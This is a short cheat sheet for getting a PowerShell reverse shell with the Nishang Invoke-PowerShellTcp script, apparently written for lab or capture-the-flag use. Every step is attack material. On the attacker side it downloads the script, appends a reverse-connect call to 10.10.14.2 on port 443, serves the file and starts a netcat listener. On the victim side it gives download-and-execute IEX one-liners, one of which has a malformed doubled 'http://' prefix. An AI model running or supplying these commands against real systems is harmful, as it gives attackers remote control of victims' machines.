## Goals
* Get reverse shell using PowerShell
* More here: https://github.com/lethanhtung01011980/Notes/wiki/nishang_PS

## Steps
In Attacker PC
* `wget https://raw.githubusercontent.com/samratashok/nishang/master/Shells/Invoke-PowerShellTcp.ps1`
* `echo 'Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.2 -Port 443' >> Invoke-PowerShellTcp.ps1`
* `python3 -m http.server 80`
* `nc -nlvp 443`

In victim PC, to download psl
* `Powershell -c iex(new-object net.webclient).downloadstring('http://10.10.14.2/Invoke-PowerShellTcp.ps1')`
* `powershell.exe "IEX(New-Object Net.WebClient).downloadString('http://http://10.10.14.2/Invoke-PowerShellTcp.ps1')"`

